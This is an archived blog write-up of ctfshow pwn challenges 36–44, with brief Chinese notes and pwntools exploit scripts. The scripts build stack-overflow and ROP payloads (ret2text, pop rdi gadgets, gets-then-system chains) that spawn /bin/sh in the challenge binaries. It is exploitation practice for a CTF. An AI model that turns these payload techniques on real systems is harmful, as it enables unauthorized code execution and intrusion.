---
title: ctfshow刷题wp
author: grand
blog_name: grand
blog_url: https://bygeee.github.io/
source_url: https://bygeee.github.io/2025/07/24/ctfshow%E5%88%B7%E9%A2%98wp
published_at: '2025-07-23'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: ctfshow刷题wp栈溢出pwn36 12345678from pwn import *p = process('./pwn')# p = remote('pwn.challenge.ctf.show', 28250)payload
  = cyclic(0x2
license: 版权归原作者所有
content_hash: sha256:8c3f56c1c3e08afd1ee563531e99121252d7f956b8fdc698688fe8d36d8e1882
---

> **原文标题**：ctfshow刷题wp
> **作者 / 博客**：grand（[grand](https://bygeee.github.io/)）
> **原文链接**：<https://bygeee.github.io/2025/07/24/ctfshow%E5%88%B7%E9%A2%98wp>
> **发布日期**：2025-07-23 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

grand2025-07-242025-07-24

# ctfshow刷题wp

# 栈溢出

## pwn36

![image](./images/01.webp)

```
from pwn import *

p = process('./pwn')

# p = remote('pwn.challenge.ctf.show', 28250)
payload = cyclic(0x28+4) + p32(0x8048586)
p.sendline(payload)
p.interactive()
```

‍

## pwn37

![image](./images/02.webp)

![image](./images/03.webp)

```
from pwn import *

p = process('./pwn')

# p = remote('pwn.challenge.ctf.show', 28250)
get_flag = 0x08048521
payload = cyclic(0x12 + 0x4) + p32(get_flag)

p.sendline(payload)
p.interactive()
```

‍

## pwn38

涉及到了栈对齐

```
from pwn import *

p = process('./pwn')

# p = remote('pwn.challenge.ctf.show', 28250)
get_flag = 0x400657

retn=0x40066d

payload = b'a'*(0xA+8) + p64(retn) + p64(get_flag)
gdb.attach(p)
p.sendline(payload)
p.interactive()
```

‍

## pwn39

使用32位的参数传递规则来处理 参数传入栈上

```
from pwn import *

p = process('./pwn')

system_address=0x80483A0

second_data=0

first_data=0x8048750

payload = b'a'*(0x12+4) + p32(system_address)+p32(second_data)+p32(first_data)

p.sendline(payload)
p.interactive()
```

‍

## pwn40

这次是64位 拿的寄存器传递参数 这次还是要将参数放入栈中 使用pop 传递给rdi

```
ROPgadget --binary pwn --only "pop|ret"
```

```
from pwn import *

p = process('./pwn')

system_address=0x400520

bin_sh=0x400808

pop_rdi_retn=0x4007e3

retn=0x4004fe

payload = b'a'*(0xa+8) + p64(pop_rdi_retn)+p64(bin_sh)+p64(retn)+p64(system_address)

p.sendline(payload)
p.interactive()
```

‍

‍

## pwn41

32位 只有sh 没有bin/sh 大差不差 直接栈传递参数就行

```
from pwn import *

p = process('./pwn')

system_address=0x80483D0

first_data=0x80487BA

second_data=0

payload = b'a'*(0x12+4) +p32(system_address)+p32(0)+p32(first_data)

p.sendline(payload)

p.interactive()
```

‍

## pwn42

64位就是要考虑栈对齐和使用寄存器传递了

```
from pwn import *

p = process('./pwn')

system_address=0x400560

bin_sh=0x400872

pop_rdi_retn=0x400843

retn=0x40053e

payload = b'a'*(0xa+8) + p64(pop_rdi_retn)+p64(bin_sh) +p64(retn)+p64(system_address)

p.sendline(payload)

p.interactive()
```

‍

## pwn43

```
from pwn import *

# 设置调试模式
context.log_level = 'debug'

# 启动进程并附加GDB
io = process("./pwn")
gdb.attach(io, """
b *main
b *vulnerable_function
c
""")

# 定义关键地址
buf2 = 0x0804B060
system = 0x08048450
gets = 0x08048420

# 构造payload
payload = b'a'*(0x6c + 4)       # 填充缓冲区 + EBP
payload += p32(gets)            # 覆盖返回地址为gets
payload += p32(system)          # gets的返回地址（执行完gets后跳转到system）
payload += p32(buf2)            # gets的参数（写入位置）
payload += p32(buf2)            # system的参数（/bin/sh的地址）

# 调试信息
log.info("Payload length: %d" % len(payload))
log.info("Payload hex: %s" % payload.hex())

# 发送payload
pause()
io.sendline(payload)
io.sendline(b"/bin/sh")         # gets读取的内容

# 交互模式
io.interactive()
```

这里使用的是栈传递参数 由于call相当于 push了返回地址和jmp到了jmp 所以这里是直接使用的jmp的地址并且直接把返回地址压栈进去了

```
|-------------------|
| 返回地址          | ← gets执行完后要返回的地址
| 缓冲区指针        | ← gets的参数（写入位置）
|-------------------|
```

‍

‍

## pwn44

使用寄存器传递参数 考虑对齐问题

```
from pwn import *

p = process('./pwn')

get_address=0x0400530

pop_rdi_ret=0x4007f3

buf2_address=0x602080

retn=0x4004fe

system_address=0x400520

payload=b'a'*(0xa+8)
payload+=p64(pop_rdi_ret)
payload+=p64(buf2_address)
payload+=p64(get_address)

payload+=p64(pop_rdi_ret)
payload+=p64(buf2_address)
payload+=p64(system_address)

p.sendline(payload)
p.sendline(b"/bin/sh")
p.interactive()
```

‍
